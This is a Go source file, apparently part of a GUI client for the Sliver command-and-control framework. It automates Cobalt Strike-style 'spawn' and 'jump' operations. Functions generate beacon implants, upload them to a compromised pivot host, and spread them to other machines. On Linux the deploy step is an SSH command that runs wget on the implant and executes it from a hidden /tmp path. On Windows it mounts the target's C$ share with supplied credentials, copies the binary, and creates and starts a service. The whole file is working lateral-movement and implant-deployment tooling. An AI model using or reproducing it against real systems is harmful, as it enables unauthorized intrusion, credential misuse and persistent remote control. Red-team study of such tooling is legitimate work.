package app

import (
	"fmt"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/clientpb"
	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Auto-Generate Implants (CS spawn/jump style) ─────────────────────────────

// ScriptSpawnLinux generates a fresh Linux beacon from a listener and deploys via SSH.
// Like CS: "jump ssh <target> <listener>" → new beacon appears.
func (a *App) ScriptSpawnLinux(sessionID, targetHost string, targetPort int, user, pass, listenerURL string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetPort == 0 {
		targetPort = 22
	}
	if listenerURL == "" {
		return ScriptResult{Error: a.uiText("Provide listener C2 URL (e.g. mtls://192.168.50.30:8443 or http://10.10.10.1:8080)", "请提供监听器 C2 URL（例如 mtls://192.168.50.30:8443 或 http://10.10.10.1:8080）")}
	}
	a.audit.log("script-spawn-linux", sessionID, fmt.Sprintf("→ %s@%s via %s", user, targetHost, listenerURL))

	if warn := a.checkListenerPorts([]string{listenerURL}); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate a fresh implant
	implantData, implantName, err := a.autoGenerate("linux", "amd64", listenerURL, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to pivot
	remotePath := "/tmp/." + implantName
	if _, err := client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path: remotePath, Data: implantData, IsIOC: false,
		Request: &commonpb.Request{SessionID: sessionID},
	}); err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload to pivot failed: %v", "上传到 Pivot 失败：%v"), err)}
	}
	_, _ = client.RPC.Chmod(a.ctx, &sliverpb.ChmodReq{
		Path: remotePath, FileMode: "0755",
		Request: &commonpb.Request{SessionID: sessionID},
	})

	// Serve from pivot
	pivotIP, iperr := a.getPivotInternalIP(sessionID)
	if iperr != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("cannot determine pivot IP: %v", "无法确定 Pivot IP：%v"), iperr)}
	}
	httpPort := pivotHTTPPort()
	_, _ = a.executeShellCmd(sessionID, pivotServeCmd(httpPort))
	time.Sleep(2 * time.Second)

	// SSH to target: download + run
	deployCmd := fmt.Sprintf("wget -q http://%s:%d/%s -O /tmp/.%s && chmod +x /tmp/.%s && /tmp/.%s &",
		pivotIP, httpPort, implantName, implantName, implantName, implantName)

	resp, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user, Hostname: targetHost, Port: uint32(targetPort),
		Password: pass, Command: deployCmd,
		Request: &commonpb.Request{SessionID: sessionID},
	})

	out := ""
	if resp != nil {
		out = resp.StdOut + resp.StdErr
	}
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("deploy failed: %v\n%s", "部署失败：%v\n%s"), err, out)}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("[+] Spawned beacon on %s@%s\n[+] C2: %s\n[+] A new beacon will appear in the GUI shortly.\n%s", "[+] 已在 %s@%s 上生成信标\n[+] C2：%s\n[+] 新信标很快会出现在 GUI 中。\n%s"), user, targetHost, listenerURL, out)}
}

// ScriptSpawnWindows generates a fresh Windows beacon and deploys via PsExec-style.
// Like CS: "jump psexec64 <target> <listener>" → new beacon appears.
func (a *App) ScriptSpawnWindows(sessionID, targetHost string, targetPort int, user, pass, listenerURL string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if listenerURL == "" {
		return ScriptResult{Error: a.uiText("Provide listener C2 URL (e.g. mtls://10.10.10.1:8443 or http://10.10.10.1:8080)", "请提供监听器 C2 URL（例如 mtls://10.10.10.1:8443 或 http://10.10.10.1:8080）")}
	}
	a.audit.log("script-spawn-windows", sessionID, fmt.Sprintf("→ %s@%s via %s", user, targetHost, listenerURL))

	if warn := a.checkListenerPorts([]string{listenerURL}); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate a fresh Windows implant
	implantData, implantName, err := a.autoGenerate("windows", "amd64", listenerURL, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to current session (the pivot)
	localRemote := `C:\Windows\Temp\` + implantName + ".exe"
	if _, err := client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path: localRemote, Data: implantData, IsIOC: false,
		Request: &commonpb.Request{SessionID: sessionID},
	}); err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload to pivot failed: %v", "上传到 Pivot 失败：%v"), err)}
	}

	// Copy to target via SMB + create service + start
	targetRemote := `C:\Windows\Temp\` + implantName + ".exe"
	svcName := "Svc" + implantName[:6]
	cmds := []string{
		fmt.Sprintf(`net use \\%s\C$ /user:"%s" "%s"`, targetHost, user, pass),
		fmt.Sprintf(`copy /Y "%s" "\\%s\C$\Windows\Temp\%s.exe"`, localRemote, targetHost, implantName),
		fmt.Sprintf(`sc \\%s create %s binpath= "%s" start= demand`, targetHost, svcName, targetRemote),
		fmt.Sprintf(`sc \\%s start %s`, targetHost, svcName),
	}
	output, ferr := a.executeShellCmd(sessionID, strings.Join(cmds, " & "))
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}

	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("[+] Spawned on %s via PsExec\n[+] Service: %s\n[+] C2: %s\n[+] New beacon incoming...\n%s", "[+] 已通过 PsExec 在 %s 上生成\n[+] 服务：%s\n[+] C2：%s\n[+] 新信标即将回连…\n%s"), targetHost, svcName, listenerURL, output)}
}

// checkListenerPorts returns a human-readable warning if none of the given C2
// URLs have a matching running listener port on the teamserver. Empty string
// means a viable listener is up (or we couldn't resolve any port, in which case
// we do not block). This is what turns a silent no-show spawn into an actionable
// error instead of "will appear shortly" for an implant that can never check in.
func (a *App) checkListenerPorts(c2URLs []string) string {
	lang := a.currentLanguage()
	client, err := a.requireClient()
	if err != nil {
		return err.Error()
	}
	jobs, err := client.RPC.GetJobs(a.ctx, &commonpb.Empty{})
	if err != nil {
		return "" // can't list jobs — don't block the spawn on our own check
	}

	livePorts := map[uint32]bool{}
	var have []string
	for _, j := range jobs.Active {
		if j.Port != 0 {
			livePorts[j.Port] = true
		}
		have = append(have, fmt.Sprintf("%s:%d", strings.ToLower(j.Name), j.Port))
	}

	// Match by port (the strongest signal — e.g. a C2 on :31337 with no listener
	// there). Only warn when we positively know no port matches.
	var wanted []string
	sawPort := false
	for _, cu := range c2URLs {
		u, perr := url.Parse(cu)
		if perr != nil || u.Port() == "" {
			continue
		}
		p64, cerr := strconv.ParseUint(u.Port(), 10, 32)
		if cerr != nil {
			continue
		}
		sawPort = true
		wanted = append(wanted, cu)
		if livePorts[uint32(p64)] {
			return "" // a listener is bound on this C2 port
		}
	}
	if !sawPort {
		return "" // couldn't resolve any port — don't block
	}
	return fmt.Sprintf(localizedText(lang,
		"target C2 %s but no listener is running on that port.\nActive listeners: %s.\nStart a matching listener (Listeners panel, or e.g. `mtls <port>` in the server console) or use a C2 that matches a live listener.",
		"目标 C2 为 %s，但对应端口上没有正在运行的监听器。\n活动监听器：%s。\n请启动匹配的监听器（“监听器”面板，或在服务器控制台中使用 `mtls <port>`），或改用与活动监听器匹配的 C2。"),
		strings.Join(wanted, ", "), strings.Join(have, ", "))
}

// checkProfileListener is the profile-name form of checkListenerPorts: it loads
// the profile and checks all of its C2 endpoints.
func (a *App) checkProfileListener(profileName string) string {
	config, err := a.profileConfig(profileName)
	if err != nil {
		return fmt.Sprintf(a.uiText("failed to load profile '%s': %v", "加载配置 '%s' 失败：%v"), profileName, err)
	}
	var urls []string
	for _, c2 := range config.C2 {
		urls = append(urls, c2.URL)
	}
	return a.checkListenerPorts(urls)
}

// autoGenerate builds a fresh implant. profileOrURL may be EITHER a saved
// profile name (resolved via profileConfig) OR a raw C2 URL like
// "mtls://10.10.10.1:8443" (built directly). The URL form is what the remote
// spawn recipes (ScriptSpawnLinux/Windows) pass; the profile form is what the
// local spawn passes.
func (a *App) autoGenerate(osTarget, arch, profileOrURL string, isBeacon bool) ([]byte, string, error) {
	client, err := a.requireClient()
	if err != nil {
		return nil, "", err
	}

	if profileOrURL == "" {
		return nil, "", fmt.Errorf("%s", a.uiText("a profile name or C2 URL is required", "配置名称或 C2 URL 不能为空"))
	}

	var config *clientpb.ImplantConfig
	if strings.Contains(profileOrURL, "://") {
		// Raw C2 URL — build a config directly (no saved profile needed).
		config = a.buildImplantConfig(GenerateRequest{
			GOOS:   osTarget,
			GOARCH: arch,
			Format: "exe",
			C2URL:  profileOrURL,
			Beacon: isBeacon,
		})
	} else {
		config, err = a.profileConfig(profileOrURL)
		if err != nil {
			return nil, "", fmt.Errorf(a.uiText("failed to load profile '%s': %v", "加载配置 '%s' 失败：%v"), profileOrURL, err)
		}
	}

	// Override the OS/Arch based on what the user requested via spawn
	if osTarget != "" {
		config.GOOS = osTarget
	}
	if arch != "" {
		config.GOARCH = arch
	}
	config.IsBeacon = isBeacon
	if isBeacon && config.BeaconInterval <= 0 {
		// A profile built for session mode has no interval; forcing beacon mode
		// without one yields a 0s-interval beacon that never schedules a check-in
		// (queued commands like `interactive`/`pwd` never run). Default to 60s.
		config.BeaconInterval = 60 * int64(time.Second)
	}
	config.Format = clientpb.OutputFormat_EXECUTABLE

	generated, err := client.RPC.Generate(a.ctx, &clientpb.GenerateReq{Config: config})
	if err != nil {
		return nil, "", fmt.Errorf(a.uiText("generate from '%s' failed: %v", "从 '%s' 生成失败：%v"), profileOrURL, err)
	}
	if generated.File == nil || len(generated.File.Data) == 0 {
		return nil, "", fmt.Errorf(a.uiText("generate returned empty implant (source: %s)", "生成结果为空植入体（来源：%s）"), profileOrURL)
	}

	implantName := fmt.Sprintf("spawn_%d", time.Now().UnixNano()%1000000)
	return generated.File.Data, implantName, nil
}

// ─── Spawn (local — like CS "spawn x64 http") ────────────────────────────────

// ScriptSpawnLocal generates a new implant and runs it on the CURRENT session's host.
// No credentials needed — you already have access. Gets you a second callback
// on a different listener/protocol.
//
// Usage from console: spawn <os> <arch> <profile_name>
//
//	spawn windows x64 my-http-profile
//	spawn linux x64 my-mtls-profile
func (a *App) ScriptSpawnLocal(sessionID, targetOS, arch, profileName string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	a.audit.log("script-spawn-local", sessionID, fmt.Sprintf("%s/%s %s", targetOS, arch, profileName))

	if _, serr := a.requireSession(sessionID); serr != nil {
		return ScriptResult{Error: serr.Error()}
	}

	if profileName == "" {
		return ScriptResult{Error: a.uiText("Profile name required.\n\nCreate a profile first:\n  1. GUI → Profiles panel → Create\n  2. Or Server console: profiles new --mtls 10.10.10.1:8443 --os windows --arch amd64 --beacon --name my-profile\n\nThen: spawn windows x64 my-profile", "配置名称不能为空。\n\n请先创建配置：\n  1. GUI → “配置”面板 → 创建\n  2. 或在服务器控制台中执行：profiles new --mtls 10.10.10.1:8443 --os windows --arch amd64 --beacon --name my-profile\n\n然后执行：spawn windows x64 my-profile")}
	}

	// Resolve OS
	if targetOS == "" {
		targetOS = "windows"
	}
	if arch == "" {
		arch = "amd64"
	}
	switch arch {
	case "x64", "64":
		arch = "amd64"
	case "x86", "32":
		arch = "386"
	}

	// Pre-flight: make sure the profile's C2 actually has a live listener behind
	// it. Without this the implant is happily generated + run but silently never
	// checks in (dead port, or a stale server with a mismatched CA → the beacon
	// gets "x509: certificate signed by unknown authority" and never appears).
	if warn := a.checkProfileListener(profileName); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate the implant from the profile
	implantData, implantName, err := a.autoGenerate(targetOS, arch, profileName, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to the current session
	var remotePath string
	if targetOS == "windows" {
		remotePath = `C:\Windows\Temp\` + implantName + ".exe"
	} else {
		remotePath = "/tmp/." + implantName
	}

	_, err = client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path:    remotePath,
		Data:    implantData,
		IsIOC:   false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload failed: %v", "上传失败：%v"), err)}
	}

	// Make executable (Linux)
	if targetOS != "windows" {
		_, _ = client.RPC.Chmod(a.ctx, &sliverpb.ChmodReq{
			Path: remotePath, FileMode: "0755",
			Request: &commonpb.Request{SessionID: sessionID},
		})
	}

	// Execute it
	var execPath string
	var execArgs []string
	if targetOS == "windows" {
		execPath = remotePath
		execArgs = []string{}
	} else {
		execPath = "/bin/sh"
		execArgs = []string{"-c", remotePath + " &"}
	}

	// Snapshot existing agents so we can detect the new one after execution.
	before := a.snapshotAgentIDs()

	_, err = client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    execPath,
		Args:    execArgs,
		Output:  false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("execution failed: %v", "执行失败：%v"), err)}
	}

	a.UpdateKillChain("access")
	if sess, e := a.requireSession(sessionID); e == nil {
		a.AddIOC(sess.Hostname, "file", remotePath, fmt.Sprintf("Spawned %s/%s (%s)", targetOS, arch, profileName))
	}

	// Verify it actually checked in rather than claiming "will appear shortly".
	newAgent := a.waitForNewAgent(before, 12*time.Second)
	if newAgent != "" {
		return ScriptResult{
			Success: true,
			Output: fmt.Sprintf(a.uiText("[+] Spawned %s/%s from profile '%s'\n[+] Path: %s\n[+] Checked in: %s", "[+] 已生成 %s/%s（配置 '%s'）\n[+] 路径：%s\n[+] 已回连：%s"),
				targetOS, arch, profileName, remotePath, newAgent),
		}
	}
	return ScriptResult{
		Success: true,
		Output: fmt.Sprintf(a.uiText("[+] Spawned %s/%s from profile '%s'\n[+] Path: %s\n[!] No check-in within 12s. If this profile is a beacon, wait for its check-in interval. Otherwise verify the listener is up and matches the profile's C2, and that AV isn't blocking the implant.", "[+] 已生成 %s/%s（配置 '%s'）\n[+] 路径：%s\n[!] 12 秒内未回连。如果该配置是信标，请等待其回连间隔；否则请确认监听器正在运行且与配置的 C2 匹配，并检查 AV 是否阻止了植入体。"),
			targetOS, arch, profileName, remotePath),
	}
}

// findListenerURL finds a running listener of the given type and returns its C2 URL.
//
//nolint:unused // helper for upcoming spawn/jump flows that build against a live listener
func (a *App) findListenerURL(listenerType string) (string, error) {
	client, err := a.requireClient()
	if err != nil {
		return "", err
	}

	jobs, err := client.RPC.GetJobs(a.ctx, &commonpb.Empty{})
	if err != nil {
		return "", fmt.Errorf(a.uiText("cannot list jobs: %v", "无法列出作业：%v"), err)
	}

	listenerType = strings.ToLower(listenerType)

	for _, job := range jobs.Active {
		jobName := strings.ToLower(job.Name)
		// Match listener type
		matched := false
		switch listenerType {
		case "mtls", "tls":
			matched = strings.Contains(jobName, "mtls") || strings.Contains(jobName, "mutual")
		case "http":
			matched = strings.Contains(jobName, "http") && !strings.Contains(jobName, "https")
		case "https":
			matched = strings.Contains(jobName, "https")
		case "dns":
			matched = strings.Contains(jobName, "dns")
		case "wg", "wireguard":
			matched = strings.Contains(jobName, "wg") || strings.Contains(jobName, "wireguard")
		default:
			// Try exact match
			matched = strings.Contains(jobName, listenerType)
		}

		if matched {
			host := "0.0.0.0"
			port := job.Port
			// Build URL
			proto := listenerType
			if proto == "tls" {
				proto = "mtls"
			}
			return fmt.Sprintf("%s://%s:%d", proto, host, port), nil
		}
	}

	return "", fmt.Errorf(a.uiText("no active '%s' listener found. Start one first (Listeners panel or: mtls/http/https/dns in Server console)", "未找到活动的 '%s' 监听器。请先启动监听器（“监听器”面板，或在服务器控制台中使用 mtls/http/https/dns）"), listenerType)
}
